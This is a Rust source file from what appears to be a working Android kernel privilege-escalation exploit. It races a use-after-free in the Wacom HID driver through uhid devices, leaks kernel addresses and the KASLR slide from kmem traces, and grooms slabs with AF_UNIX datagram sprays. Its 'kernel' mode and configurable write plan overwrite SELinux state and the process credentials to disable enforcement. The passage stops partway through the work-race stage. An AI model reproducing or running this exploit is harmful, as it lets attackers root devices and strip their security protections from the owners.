//! Race orchestration for the shared->pen UAF (reference method).
//!
//! Preemption design (ported facts):
//!  - pad senders pinned to CPU0 run SCHED_IDLE, so ANY runnable CFS task
//!    on that CPU preempts them at the next preemption point;
//!  - the helper on CPU1 destroys the pen and sprays the 8 KiB fake
//!    hid_device immediately (the slot free is synchronous in destroy);
//!  - a waker keeps CPU0 busy across the window, so a preempted sender
//!    stays frozen until F is confirmed reclaimed in the kmem trace;
//!  - only then are the senders released and the stale call runs.
//!
//! Default mode is the benign canary: the fake field copies 0x41/0x42
//! into a datagram we own.  P3_RACE=kernel switches to the real stores.

use crate::fake::{self, Store};
use crate::trace;
use crate::uhid::{self, Dev, Event};
use std::io::Read;
use std::os::unix::net::UnixDatagram;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

const O_NONBLOCK: i32 = 0o4000;
const SCHED_IDLE: i32 = 5;

#[repr(C)]
struct SchedParam {
    sched_priority: i32,
}

extern "C" {
    fn sched_setaffinity(pid: i32, cpusetsize: usize, mask: *const u64) -> i32;
    fn sched_setscheduler(pid: i32, policy: i32, param: *const SchedParam) -> i32;
    fn syscall(num: i64, ...) -> i64;
    fn setsockopt(fd: i32, level: i32, optname: i32, optval: *const u8, optlen: u32) -> i32;
}

/// Crash-proof stage log: every line lands on disk before returning, so a
/// hard reset a moment later cannot lose it.
/// Kernel symbol snapshot (name + link address) for this build; the
/// per-boot kallsyms view is generated from it at runtime.
pub(crate) static KSYMS_EMBED: &[u8] = include_bytes!("../work/ksyms_raw.txt");

pub fn slog(msg: &str) {
    use std::io::Write;
    eprintln!("{msg}");
    use std::sync::Mutex;
    static F: Mutex<Option<std::fs::File>> = Mutex::new(None);
    let mut g = F.lock().unwrap();
    if g.is_none() {
        if let Ok(f) = std::fs::OpenOptions::new()
            .create(true)
            .append(true)
            .open("/data/local/tmp/wr_slog.txt")
        {
            *g = Some(f);
        }
    }
    if let Some(f) = g.as_mut() {
        let _ = writeln!(f, "{msg}");
        let _ = f.sync_data();
    }
}

macro_rules! sl {
    ($($t:tt)*) => {
        crate::race::slog(&format!($($t)*))
    };
}

fn tune_udp(s: &std::net::UdpSocket) {
    use std::os::unix::io::AsRawFd;
    let v: i32 = 32 * 1024 * 1024;
    let b = v.to_ne_bytes();
    for opt in [7i32, 8] {
        unsafe {
            setsockopt(s.as_raw_fd(), 1, opt, b.as_ptr(), 4);
        }
    }
}

fn pin_cpu(cpu: usize) {
    let mask: u64 = 1 << cpu;
    unsafe {
        sched_setaffinity(0, 8, &mask);
    }
}

fn set_idle() -> i32 {
    unsafe { sched_setscheduler(0, SCHED_IDLE, &SchedParam { sched_priority: 0 }) }
}

fn gettid() -> i32 {
    unsafe { syscall(178, 0, 0, 0, 0, 0, 0) as i32 } // arm64 __NR_gettid
}

fn pump_start(dev: &mut Dev, ms: u64) {
    let dl = Instant::now() + Duration::from_millis(ms);
    let mut buf = [0u8; 24];
    let mut started = false;
    while Instant::now() < dl && !started {
        while let Ok(Some(ev)) = dev.try_read() {
            match ev.kind() {
                uhid::UHID_START => started = true,
                uhid::UHID_OPEN => started = true,
                uhid::UHID_GET_REPORT => {
                    let _ = dev.send(&Event::get_report_reply(ev.id(), &[]));
                }
                uhid::UHID_SET_REPORT => {
                    let _ = dev.send(&Event::set_report_reply(ev.id()));
                }
                _ => {}
            }
        }
        std::thread::sleep(Duration::from_millis(2));
    }
    let _ = buf;
    let _ = &mut buf[0];
}

struct Pump(Arc<Mutex<Dev>>);

impl Pump {
    fn pump(&self) {
        if let Ok(mut g) = self.0.try_lock() {
            while let Ok(Some(ev)) = g.try_read() {
                match ev.kind() {
                    uhid::UHID_GET_REPORT => {
                        let _ = g.send(&Event::get_report_reply(ev.id(), &[]));
                    }
                    uhid::UHID_SET_REPORT => {
                        let _ = g.send(&Event::set_report_reply(ev.id()));
                    }
                    _ => {}
                }
            }
        }
    }
}

fn make_dev(name: &str, phys: &str, pid: u32, desc: &[u8]) -> Result<Dev, String> {
    let mut d = Dev::open().map_err(|e| e.to_string())?;
    d.send(&Event::create2(
        name,
        phys,
        "",
        desc,
        uhid::BUS_USB,
        uhid::VENDOR_WACOM,
        pid,
        0x0100,
        0,
    ))
    .map_err(|e| e.to_string())?;
    pump_start(&mut d, 3000);
    Ok(d)
}

/// Create a device whose probe blocks on feature GETs (contactmax pen)
/// while a concurrent pump on the same fd answers them, so touch_max
/// stays 0 and later work-time parses issue the GET we can freeze on.
fn make_dev_concurrent_pump(
    name: &str,
    phys: &str,
    pid: u32,
    desc: &[u8],
) -> Result<Dev, String> {
    use std::io::Write;
    let mut d = Dev::open().map_err(|e| e.to_string())?;
    let mut rf = d.f.try_clone().map_err(|e| e.to_string())?;
    let mut wf = d.f.try_clone().map_err(|e| e.to_string())?;
    let stop = Arc::new(AtomicBool::new(false));
    let stop2 = stop.clone();
    let pump = std::thread::spawn(move || {
        let mut buf = vec![0u8; 4380];
        while !stop2.load(Ordering::Relaxed) {
            match rf.read(&mut buf) {
                Ok(n) if n >= 4 => {
                    let kind = u32::from_le_bytes(buf[0..4].try_into().unwrap());
                    if kind == uhid::UHID_GET_REPORT {
                        let mut ev = Event::zeroed(uhid::UHID_GET_REPORT_REPLY);
                        ev.put_u32(4, u32::from_le_bytes(buf[4..8].try_into().unwrap()));
                        ev.put_u16(8, 0);
                        ev.put_u16(10, 3);
                        ev.buf[12] = buf.get(8).copied().unwrap_or(0);
                        let _ = wf.write_all(&ev.buf);
                    } else if kind == uhid::UHID_SET_REPORT {
                        let mut ev = Event::zeroed(uhid::UHID_SET_REPORT_REPLY);
                        ev.put_u32(4, u32::from_le_bytes(buf[4..8].try_into().unwrap()));
                        ev.put_u16(8, 0);
                        let _ = wf.write_all(&ev.buf);
                    }
                }
                Ok(_) => {}
                Err(_) => {
                    if stop2.load(Ordering::Relaxed) {
                        break;
                    }
                    std::thread::sleep(std::time::Duration::from_millis(1));
                }
            }
        }
    });
    std::thread::sleep(std::time::Duration::from_millis(2));
    let r = d
        .send(&Event::create2(
            name, phys, "", desc, uhid::BUS_USB, uhid::VENDOR_WACOM, pid, 0x0100, 0,
        ))
        .map_err(|e| e.to_string());
    std::thread::sleep(std::time::Duration::from_millis(30));
    stop.store(true, Ordering::Relaxed);
    let _ = pump.join();
    r.map(|_| d)
}

fn leak_addr(pid: u32, req: u32, last: bool, cpu: Option<usize>) -> Option<u64> {
    let _ = cpu;
    let recs = trace::scan();
    let mut hits: Vec<&trace::Rec> = recs
        .iter()
        .filter(|r| r.pid == pid && r.req == req as u64)
        .collect();
    let v = if last { hits.pop() } else { hits.first().copied() };
    v.map(|r| r.ptr)
}

pub fn stage_race_a() -> bool {
    let kernel_mode = std::env::var("P3_RACE").map(|v| v == "kernel").unwrap_or(false);
    let cycles: usize = std::env::var("P3_CYCLES").ok().and_then(|v| v.parse().ok()).unwrap_or(8);
    let wake_us: u64 = std::env::var("P3_WAKE_US").ok().and_then(|v| v.parse().ok()).unwrap_or(40);

    let slide = match trace::current_slide().or_else(|| {
        if trace::stage_slide() { trace::current_slide() } else { None }
    }) {
        Some(s) => s,
        None => {
            eprintln!("[-] slide unavailable");
            return false;
        }
    };
    eprintln!("[r] mode={} slide={slide:#x}", if kernel_mode { "kernel" } else { "canary" });

    // Pad on CPU0 (the device whose report reroutes into shared->pen).
    if let Err(e) = trace::arm() {
        eprintln!("[-] arm: {e}");
        return false;
    }
    pin_cpu(0);
    let pad = match make_dev("ra-pad", "rarace/0", uhid::PID_BAMBOO_PAD, &crate::hid::bamboo_pad_descriptor()) {
        Ok(d) => d,
        Err(e) => {
            eprintln!("[-] pad: {e}");
            return false;
        }
    };
    let pad = Arc::new(Mutex::new(pad));
    let _pump = Pump(pad.clone());

    // Anchor device: wacom-bound, its input_buf holds our fake report tree.
    let anchor = match make_dev("ra-anchor", "rarace/a", uhid::PID_BAMBOO_PAD, &crate::hid::bamboo_pen_descriptor()) {
        Ok(d) => d,
        Err(e) => {
            eprintln!("[-] anchor: {e}");
            return false;
        }
    };
    let anchor = Arc::new(Mutex::new(anchor));
    // Keep anchor events drained by the same pump pattern.
    let anchor_pump = Pump(anchor.clone());

    let me = std::process::id();
    let u = match leak_addr(me, 0x2420, true, None) {
        Some(v) => v,
        None => {
            eprintln!("[-] no uhid_device (anchor) addr in trace");
            return false;
        }
    };
    // Canary datagram T (only in canary mode).
    let mut txd: Option<UnixDatagram> = None;
    let mut rxd: Option<UnixDatagram> = None;
    let t = if !kernel_mode {
        let (tx, rx) = match UnixDatagram::pair() {
            Ok(v) => v,
            Err(e) => {
                eprintln!("[-] canary pair: {e}");
                return false;
            }
        };
        let _ = tx.send(&vec![0xAAu8; 512]);
        let recs = trace::scan();
        let cand = recs
            .iter()
            .filter(|r| r.pid == me && r.req == r.alloc && (0x200..=0x800).contains(&r.req))
            .last()
            .map(|r| r.ptr);
        if std::env::var("P3_DEBUG").is_ok() {
            for r in recs
                .iter()
                .filter(|r| r.pid == me && (0x100..=0x1000).contains(&r.req))
                .take(12)
            {
                eprintln!(
                    "[d] my rec req={:#x} alloc={:#x} site={:#x} ptr={:#x}",
                    r.req, r.alloc, r.call_site, r.ptr
                );
            }
        }
        let t = match cand {
            Some(v) => v,
            None => {
                eprintln!("[-] no canary datagram addr in trace");
                return false;
            }
        };
        txd = Some(tx);
        rxd = Some(rx);
        t
    } else {
        0
    };
    eprintln!("[r] anchor u={u:#x} canary_t={t:#x}");

    // Stores + anchor data + sender payload bits.
    let (stores, body_bytes): (Vec<Store>, Vec<u8>) = if kernel_mode {
        let cred = match trace::current_cred().or_else(|| {
            if trace::stage_leak() { trace::current_cred() } else { None }
        }) {
            Some(v) => v,
            None => {
                eprintln!("[-] cred unavailable");
                return false;
            }
        };
        eprintln!("[r] cred={cred:#x}");
        let st = fake::race_a_stores(
            crate::profile::SELINUX_STATE.wrapping_add(slide),
            cred,
            crate::profile::SYS_EXIT_FUNCS.wrapping_add(slide),
        );
        // body[0..4] = selinux dword {0,0,1,0}; rest zeros
        (st, vec![0x00, 0x00, 0x01, 0x00])
    } else {
        let st = vec![Store { target: t + 64, offset: 0, size: 8, count: 2 }];
        (st, vec![0x41, 0x42])
    };
    for s in &stores {
        if let Err(e) = s.validate() {
            eprintln!("[-] {e}");
            return false;
        }
    }
    let anchor_data = match fake::build_anchor_data(u, &stores) {
        Ok(d) => d,
        Err(e) => {
            eprintln!("[-] anchor data: {e}");
            return false;
        }
    };
    if let Err(e) = anchor.lock().unwrap().send(&Event::input2(&anchor_data)) {
        eprintln!("[-] anchor fill: {e}");
        return false;
    }

    // Sender payload: [id16][0x01][value bytes][zeros...] len 32.
    let mut pl = [0u8; 32];
    pl[0] = 16;
    pl[1] = 0x01;
    for (i, b) in body_bytes.iter().enumerate() {
        if 2 + i < 32 {
            pl[2 + i] = *b;
        }
    }
    pl[31] = 0x04;

    let mut hit = false;
    for cyc in 0..cycles {
        let go = Arc::new(AtomicBool::new(false));
        let done = Arc::new(AtomicBool::new(false));
        let fail = Arc::new(AtomicBool::new(false));

        // Helper: create the pen on CPU1, leak F, pre-create the spray,
        // then on go destroy+spray+confirm.
        let (go_h, done_h, fail_h, pad_h) = (go.clone(), done.clone(), fail.clone(), pad.clone());
        let pump_h = Pump(pad_h.clone());
        let helper = std::thread::spawn(move || {
            pin_cpu(1);
            let tid = gettid() as u32;
            let _ = trace::wr("tracing_on", "1");
            let pen = match make_dev("ra-pen", "rarace/1", uhid::PID_BAMBOO_PEN, &crate::hid::bamboo_pen_descriptor()) {
                Ok(d) => d,
                Err(e) => {
                    eprintln!("cycle {cyc} pen: {e}");
                    fail_h.store(true, Ordering::Relaxed);
                    return;
                }
            };
            let mut pen = pen;
            let f = match leak_addr(tid, crate::profile::HID_DEVICE_ALLOC_REQ, true, Some(1)) {
                Some(v) => v,
                None => {
                    eprintln!("cycle {cyc}: no F for tid {tid}");
                    fail_h.store(true, Ordering::Relaxed);
                    return;
                }
            };
            if std::env::var("P3_FREEDIAG").is_ok() {
                // Neighbour grooming: keep the pages right after F busy so
                // kfree(F) cannot coalesce and returns to the order-1 list.
                let mut guards = Vec::new();
                if std::env::var("P3_GUARD").is_ok() {
                    for _ in 0..6 {
                        if let Ok(pair) = UnixDatagram::pair() {
                            let _ = pair.0.send(&vec![0x77u8; 7800]);
                            guards.push(pair);
                        }
                    }
                    eprintln!("[freediag] guards={}", guards.len());
                }
                eprintln!("[freediag] F={f:#x}; destroying pen now");
                trace::reset();
                let _ = trace::wr("tracing_on", "1");
                let _ = pen.send(&uhid::Event::zeroed(uhid::UHID_DESTROY));
                drop(pen);
                std::thread::sleep(Duration::from_millis(80));
                let _ = trace::wr("tracing_on", "0");
                let hex = format!("{f:x}");
                let text = trace::rd("trace");
                let mut n_f = 0;
                let mut n_kfree = 0;
                let mut n_rel = 0;
                let mut last_f: Vec<&str> = Vec::new();
                for line in text.lines() {
                    if line.contains("kfree_p") {
                        n_kfree += 1;
                    }
                    if line.contains("hrel_p") {
                        n_rel += 1;
                    }
                    if line.contains(&hex) {
                        n_f += 1;
                        if last_f.len() < 6 {
                            last_f.push(line);
                        }
                    }
                }
                eprintln!("[freediag] kfree_lines={n_kfree} release_lines={n_rel} f_lines={n_f}");
                for l in &last_f {
                    eprintln!("[freediag] F* {l}");
                }
                // sequence of 8K datagrams after the free
                let (tx2, _rx2) = UnixDatagram::pair().unwrap();
                trace::reset();
                let _ = trace::wr("tracing_on", "1");
                for _ in 0..8 {
                    let _ = tx2.send(&vec![0x55u8; 7800]);
                }
                std::thread::sleep(Duration::from_millis(10));
                let _ = trace::wr("tracing_on", "0");
                let recs2 = trace::scan();
                let tid2 = gettid() as u32;
                let mut k = 0;
                for r in recs2
                    .iter()
                    .filter(|r| r.pid == tid2 && r.req >= 8192 && r.alloc >= 8192)
                {
                    eprintln!(
                        "[freediag] seq{k} ptr={:#x} at_F={}",
                        r.ptr,
                        r.ptr == f
                    );
                    k += 1;
                    if k >= 10 {
                        break;
                    }
                }
                if k == 0 {
                    eprintln!("[freediag] no 8k in sequence");
                }
                drop(guards);
                std::process::exit(0);
            }
            let payload = fake::build_hid_payload(f, u);
            let mut pairs = Vec::new();
            for _ in 0..16 {
                if let Ok(p) = UnixDatagram::pair() {
                    pairs.push(p);
                }
            }
            // Slab grooming: kmalloc-8k slabs hold 4 objects; consume the
            // pen slab's remaining 3 objects so kfree(F) leaves the slab
            // in-use (never discarded to buddy), keeping F reachable
            // through the partial list.
            let mut grease = Vec::new();
            for _ in 0..3 {
                if let Ok(pair) = UnixDatagram::pair() {
                    let _ = pair.0.send(&vec![0x66u8; 7800]);
                    grease.push(pair);
                }
            }
            eprintln!("cycle {cyc}: F={f:#x} tid={tid} pairs={}", pairs.len());
            while !go_h.load(Ordering::Relaxed) {
                std::hint::spin_loop();
            }
            trace::reset();
            let _ = trace::wr("tracing_on", "1");
            let _ = pen.send(&uhid::Event::zeroed(uhid::UHID_DESTROY));
            drop(pen);
            let mut sprayed = 0usize;
            for (tx, _) in &pairs {
                for _ in 0..20 {
                    if tx.send(&payload).is_ok() {
                        sprayed += 1;
                    } else {
                        break;
                    }
                }
            }
            std::thread::sleep(Duration::from_millis(20));
            let _ = trace::wr("tracing_on", "0");
            let mut reclaimed = false;
            for attempt in 0..3 {
                let _ = &pump_h; // keep pad events drained
                let recs = trace::scan();
                let mut counts: std::collections::BTreeMap<u64, usize> =
                    std::collections::BTreeMap::new();
                for r in recs.iter().filter(|r| r.pid == tid && r.req >= 8192) {
                    *counts.entry(r.call_site).or_default() += 1;
                }
                let (site, hits) = counts
                    .iter()
                    .max_by_key(|(_, n)| **n)
                    .map(|(s, n)| (*s, *n))
                    .unwrap_or((0, 0));
                let fa = recs.iter().find(|r| r.ptr == f && r.req >= 8192 && r.pid == tid);
                reclaimed = fa.map(|r| r.call_site == site && hits >= 64).unwrap_or(false);
                if std::env::var("P3_DEBUG").is_ok() && attempt == 0 {
                    let mut shown = 0;
                    for r in recs.iter().filter(|r| r.pid == tid && r.req >= 8192).take(4) {
                        eprintln!("  [d] big req={:#x} alloc={:#x} site={:#x} ptr={:#x}", r.req, r.alloc, r.call_site, r.ptr);
                        shown += 1;
                    }
                    let _ = shown;
                    let any_f: Vec<_> = recs.iter().filter(|r| r.ptr == f).collect();
                    eprintln!("  [d] any record at F: {}", any_f.len());
                    for r in any_f.iter().take(3) {
                        eprintln!("  [d] @F req={:#x} alloc={:#x} site={:#x}", r.req, r.alloc, r.call_site);
                    }
                }
                eprintln!("  helper attempt={attempt} sprayed={sprayed} hits={hits} reclaimed={reclaimed}");
                if reclaimed {
                    break;
                }
                if attempt < 2 {
                    trace::reset();
                    let _ = trace::wr("tracing_on", "1");
                    for (tx, _) in &pairs {
                        for _ in 0..20 {
                            if tx.send(&payload).is_ok() {
                                sprayed += 1;
                            } else {
                                break;
                            }
                        }
                    }
                    std::thread::sleep(Duration::from_millis(20));
                    let _ = trace::wr("tracing_on", "0");
                }
            }
            if reclaimed {
                done_h.store(true, Ordering::Relaxed);
                std::thread::sleep(Duration::from_millis(500));
                drop(pairs);
                drop(grease);
            } else {
                fail_h.store(true, Ordering::Relaxed);
                eprintln!("cycle {cyc}: F not confirmed; parking (reboot to recover)");
                loop {
                    std::thread::sleep(Duration::from_secs(60));
                }
            }
        });

        // Senders on CPU0 in SCHED_IDLE spamming the pad report.
        let stop = Arc::new(AtomicBool::new(false));
        let started = Arc::new(AtomicUsize::new(0));
        let mut senders = Vec::new();
        for _ in 0..4 {
            let pad = pad.clone();
            let stop = stop.clone();
            let started = started.clone();
            let pl = pl;
            senders.push(std::thread::spawn(move || {
                pin_cpu(0);
                if set_idle() != 0 {
                    eprintln!("[-] SCHED_IDLE failed");
                    return;
                }
                started.fetch_add(1, Ordering::Relaxed);
                while !stop.load(Ordering::Relaxed) {
                    let mut g = pad.lock().unwrap();
                    let _ = g.send(&Event::input2(&pl));
                }
            }));
        }
        let mut ok = 0;
        for _ in 0..200 {
            ok = started.load(Ordering::Relaxed);
            if ok == 4 {
                break;
            }
            std::thread::sleep(Duration::from_millis(1));
        }
        if ok != 4 {
            eprintln!("[-] senders not ready");
            return false;
        }
        go.store(true, Ordering::Relaxed);

        // Waker: keep CPU0 busy so idle senders stay preempted/frozen.
        pin_cpu(0);
        let wd = Instant::now() + Duration::from_millis(1500);
        while Instant::now() < wd {
            if done.load(Ordering::Relaxed) || fail.load(Ordering::Relaxed) {
                break;
            }
            std::thread::sleep(Duration::from_micros(wake_us));
            std::hint::spin_loop();
        }
        stop.store(true, Ordering::Relaxed);
        for s in senders {
            let _ = s.join();
        }
        if fail.load(Ordering::Relaxed) {
            eprintln!("[-] cycle {cyc} failed; parking with the helper (reboot to recover)");
            let _ = helper.join(); // both park: never exit, never close fds
            return false;
        }
        let reclaimed = done.load(Ordering::Relaxed);
        eprintln!("cycle {cyc}: reclaimed={reclaimed}");
        // Drop the helper's pair handles: helper blocks 500ms then frees F.
        let _ = helper.join();
        if !reclaimed {
            return false;
        }

        // Check the outcome.
        if kernel_mode {
            let enf = std::fs::read_to_string("/sys/fs/selinux/enforce").unwrap_or_default();
            eprintln!("[r] enforcing={} ", enf.trim());
            if enf.trim() == "0" {
                hit = true;
                break;
            }
        } else {
            if let (Some(_tx), Some(rx)) = (txd.as_mut(), rxd.as_mut()) {
                let mut b = [0u8; 128];
                if let Ok(n) = rx.recv(&mut b) {
                    eprintln!(
                        "[r] canary recv n={n} bytes[64..66]={:02x} {:02x}",
                        b[64], b[65]
                    );
                    if n > 66 && b[64] == 0x41 && b[65] == 0x42 {
                        eprintln!("[+] BENIGN WRITE CONFIRMED");
                        hit = true;
                        break;
                    }
                }
            }
        }
        // For the next cycle the pen must be recreated; devices share phys
        // and anchor stays.  (Reference recreates both; we keep the pad.)
    }
    let _ = anchor_pump;
    hit
}

pub fn stage_leak() -> bool {
    trace::stage_leak()
}

/// Work-race stage (reference phase 2): P/H pair 0x2500 triggers the
/// mode-change work; the victim is H's devm struct wacom (kmalloc-2048),
/// reclaimed by 1500-byte datagrams while the work sits in
/// wacom_release_resources/hid_hw_stop.  The work then parses the freed
/// (reclaimed) wacom -> fake W -> its hdev X joins the write group and
/// becomes its shared->pen; a reroute report on N delivers the fake tree
/// and the field memcpy writes the canary.
/// P3_WSPECS / P3_WTARGETS / P3_WDATA: field-driven kernel-write plan.
/// Targets are link-time addresses ("s0x...", slide added), absolute
/// ("0x...", must already look like a kernel pointer) or cred-relative
/// ("cred+0xNN", resolved from the in-process keyctl leak).
#[derive(Clone, Copy)]
enum WTok {
    Abs(u64),
    Link(u64),
    Cred(u64),
}

fn parse_wplan_tokens() -> Result<Option<(Vec<(u32, u32, u32, WTok)>, Vec<u8>)>, String> {
    let specs_s = match std::env::var("P3_WSPECS") {
        Ok(v) if !v.trim().is_empty() => v,
        _ => return Ok(None),
    };
    let targets_s =
        std::env::var("P3_WTARGETS").map_err(|_| "P3_WSPECS without P3_WTARGETS".to_string())?;
    let mut fields = Vec::new();
    for part in specs_s.split(',').map(str::trim).filter(|s| !s.is_empty()) {
        let nums: Vec<u64> = part
            .split(':')
            .map(|n| n.parse::<u64>().map_err(|e| format!("spec {n}: {e}")))
            .collect::<Result<_, _>>()?;
        let (off, size, count) = match nums.as_slice() {
            [o, s, c] => (*o, *s, *c),
            _ => return Err(format!("bad spec {part}")),
        };
        fields.push((off as u32, size as u32, count as u32, WTok::Abs(0)));
    }
    let mut targets = Vec::new();
    for t in targets_s.split(',').map(str::trim).filter(|s| !s.is_empty()) {
        let v = if let Some(h) = t.strip_prefix("s0x") {
            WTok::Link(u64::from_str_radix(h, 16).map_err(|e| format!("target {t}: {e}"))?)
        } else if let Some(h) = t.strip_prefix("cred+") {
            WTok::Cred(
                u64::from_str_radix(h.trim_start_matches("0x"), 16)
                    .map_err(|e| format!("target {t}: {e}"))?,
            )
        } else {
            let h = t.strip_prefix("0x").unwrap_or(t);
            let v = u64::from_str_radix(h, 16).map_err(|e| format!("target {t}: {e}"))?;
            if v < 0xffff_0000_0000_0000 {
                return Err(format!("target {t} is not a kernel address"));
            }
            WTok::Abs(v)
        };
        targets.push(v);
    }
    if targets.len() != fields.len() || fields.len() > 3 {
        return Err(format!(
            "spec/target mismatch ({} vs {})",
            fields.len(),
            targets.len()
        ));
    }
    for (f, t) in fields.iter_mut().zip(targets) {
        f.3 = t;
    }
    let data = match std::env::var("P3_WDATA") {
        Ok(h) => {
            let h = h.trim();
            let b = h.as_bytes();
            let nib = |c: u8| -> Result<u8, String> {
                match c {
                    b'0'..=b'9' => Ok(c - b'0'),
                    b'a'..=b'f' => Ok(c - b'a' + 10),
                    b'A'..=b'F' => Ok(c - b'A' + 10),
                    _ => Err(format!("bad hex {}", c as char)),
                }
            };
            let mut v = Vec::new();
            let mut i = 0;
            while i + 1 < b.len() {
                v.push((nib(b[i])? << 4) | nib(b[i + 1])?);
                i += 2;
            }
            v
        }
        Err(_) => Vec::new(),
    };
    if data.len() > 30 {
        return Err("P3_WDATA longer than 30 bytes".into());
    }
    Ok(Some((fields, data)))
}

fn resolve_wplan(
    fields: Vec<(u32, u32, u32, WTok)>,
    data: &[u8],
    slide: u64,
    cred: u64,
) -> Result<(Vec<(u32, u32, u32, u64)>, Vec<u8>), String> {
    let mut out = Vec::with_capacity(fields.len());
    for (off, size, count, t) in fields {
        let target = match t {
            WTok::Abs(v) => v,
            WTok::Link(v) => v.wrapping_add(slide),
            WTok::Cred(o) => cred.wrapping_add(o),
        };
        if target < 0xffff_0000_0000_0000 {
            return Err(format!("target {target:#x} invalid"));
        }
        out.push((off, size, count, target));
    }
    Ok((out, data.to_vec()))
}

pub fn stage_workrace() -> bool {
    // Reference-proven flow on this exact build (worktouch_race):
    //  phys "uhidwt/99" one shared group; P 0x2500 pad, H 0x2501 contactmax
    //  pen, N/T 0x318 bamboo pads.  Slide and device addresses come from the
    //  same kmalloc events (devres is an ordinary kmalloc record at
    //  wac_site); the race releases the parked GET only after our spray
    //  allocation provably lands on the freed struct wacom.
    use std::sync::mpsc;
    pin_cpu(0);
    let t_all = std::time::Instant::now();

    // Reference flow: one trace window covers topology, slide, the cred
    // allocation and the canary/X leaks; a single CPU0 drain reads them all.
    if let Err(e) = trace::arm() {
        sl!("arm: {e}");
        return false;
    }
    trace::reset();
    let _ = trace::wr("tracing_on", "1");
    let me = std::process::id();

    let raw_plan = match parse_wplan_tokens() {
        Ok(p) => p,
        Err(e) => {
            sl!("wplan: {e}; abort");
            return false;
        }
    };
    let need_cred = std::env::var("P3_WCRED").ok().as_deref() == Some("1")
        || raw_plan
            .as_ref()
            .map(|(f, _)| f.iter().any(|x| matches!(x.3, WTok::Cred(_))))
            .unwrap_or(false);
    if need_cred {
        trace::trigger_cred_alloc();
    }

    let mut pad = match make_dev("wt-pad", "uhidwt/99", 0x2500, &crate::hid::bamboo_pad_descriptor()) {
        Ok(d) => d,
        Err(e) => { sl!("pad: {e}"); return false; }
    };
    let pen = match make_dev_concurrent_pump("wt-pen", "uhidwt/99", 0x2501, &crate::hid::contactmax_pen_descriptor()) {
        Ok(d) => d,
        Err(e) => { sl!("pen: {e}"); return false; }
    };
    let mut n = match make_dev("wt-n", "uhidwt/99", 0x318, &crate::hid::bamboo_pad_descriptor()) {
        Ok(d) => d,
        Err(e) => { sl!("n: {e}"); return false; }
    };
    let mut tdev = match make_dev("wt-touch", "uhidwt/99", 0x318, &crate::hid::bamboo_pad_descriptor()) {
        Ok(d) => d,
        Err(e) => { sl!("touch T: {e}"); return false; }
    };

    // Canary (100B AF_UNIX, req 512) and fake X (7800B, alloc 8192).
    let (ctx, crx) = match UnixDatagram::pair() {
        Ok(v) => v,
        Err(e) => { sl!("canary pair: {e}"); return false; }
    };
    if let Err(e) = ctx.send(&[0xCCu8; 100]) {
        sl!("canary send: {e}");
    }
    let (xtx, xrx) = match UnixDatagram::pair() {
        Ok(v) => v,
        Err(e) => { sl!("x pair: {e}"); return false; }
    };
    let _ = xrx.set_nonblocking(true);
    let _ = xtx.set_nonblocking(true);
    if let Err(e) = xtx.send(&vec![0u8; crate::fake::PAYLOAD_LEN]) {
        sl!("x send: {e}");
    }
    std::thread::sleep(Duration::from_millis(5));
    let _ = trace::wr("tracing_on", "0");
    let recs = trace::scan();

    let slide_env = std::env::var("P3_SLIDE_NUM")
        .ok()
        .and_then(|v| u64::from_str_radix(v.trim().trim_start_matches("0x"), 16).ok());
    let slide = match slide_env {
        Some(v) => v,
        None => {
            let mut found: Option<u64> = None;
            for r in recs
                .iter()
                .filter(|r| r.req == crate::profile::HID_DEVICE_ALLOC_REQ as u64)
            {
                if r.call_site >= crate::profile::HID_ALLOC_SITE {
                    let d = r.call_site - crate::profile::HID_ALLOC_SITE;
                    if d % crate::profile::SLIDE_ALIGN == 0 && d < (1u64 << 40) {
                        found = Some(d);
                        break;
                    }
                }
            }
            match found {
                Some(v) => v,
                None => {
                    sl!("slide: no hid record (recs={})", recs.len());
                    return false;
                }
            }
        }
    };
    if let Ok(p) = std::env::var("P3_SLIDE_OUT") {
        let _ = std::fs::write(p, format!("{slide:#x}"));
    }
    let wac_site = crate::profile::WACOM_PROBE_CALL_SITE.wrapping_add(slide);
    let skb_site = crate::profile::SKB_ALLOC_CALL_SITE.wrapping_add(slide);
    let af_site = skb_site;

    let cred = if need_cred {
        recs.iter()
            .filter(|r| {
                r.pid == me
                    && ((r.call_site & 0x1f_ffff) as u64) == crate::profile::CRED_SITE_LOW21
                    && (0x80..=0x100).contains(&r.req)
            })
            .last()
            .map(|r| r.ptr)
    } else {
        None
    };
    if need_cred && cred.is_none() {
        sl!("cred leak failed in window");
        return false;
    }
    let plan = match raw_plan {
        Some((fields, data)) => match resolve_wplan(fields, &data, slide, cred.unwrap_or(0)) {
            Ok((f, d)) => Some((f, d)),
            Err(e) => {
                sl!("wplan: {e}; abort");
                return false;
            }
        },
        None => None,
    };
    if let Some((f, _)) = &plan {
        sl!(
            "plan fields={} cred={:#x} slide={slide:#x}",
            f.len(),
            cred.unwrap_or(0)
        );
    }
    sl!(
        "slide={slide:#x} wac_site={wac_site:#x} skb_site={skb_site:#x} t_slide={}ms",
        t_all.elapsed().as_millis()
    );

    let wacom_ptrs: Vec<u64> = recs
        .iter()
        .filter(|r| r.req > 0 && r.call_site == wac_site)
        .map(|r| r.ptr)
        .collect();
    let t_wacom = match wacom_ptrs.get(3) {
        Some(v) => *v,
        None => {
            sl!("wacoms={} (need 4: P,H,N,T) — abort", wacom_ptrs.len());
            return false;
        }
    };
    sl!(
        "wacoms={} T_wacom={t_wacom:#x} t_settle={}ms",
        wacom_ptrs.len(),
        t_all.elapsed().as_millis()
    );
    let wac_set: std::collections::BTreeSet<u64> = wacom_ptrs.iter().copied().collect();

    let (canary_ptr, mut x_ptr) = match (
        recs.iter()
            .filter(|r| r.pid == me && r.call_site == af_site && r.req == 512)
            .last()
            .map(|r| r.ptr),
        recs.iter()
            .filter(|r| r.pid == me && r.call_site == af_site && r.req == 8192)
            .last()
            .map(|r| r.ptr),
    ) {
        (Some(c), Some(x)) => (c, x),
        _ => {
            sl!("canary/x leak failed (recs={})", recs.len());
            return false;
        }
    };
    sl!("canary={canary_ptr:#x} X={x_ptr:#x}");

    let mkx = |addr: u64| -> Vec<u8> {
        match &plan {
            Some((fields, _)) => crate::fake::build_x_plan(addr, slide, fields),
            None => crate::fake::build_x(addr, canary_ptr, slide),
        }
    };
    let mut xpayload = mkx(x_ptr);
    let mut placed = false;
    let mut junk = vec![0u8; 65536];
    for _ in 0..8 {
        while xrx.recv(&mut junk).is_ok() {}
        let _ = trace::wr("tracing_on", "1");
        let _ = xtx.send(&xpayload);
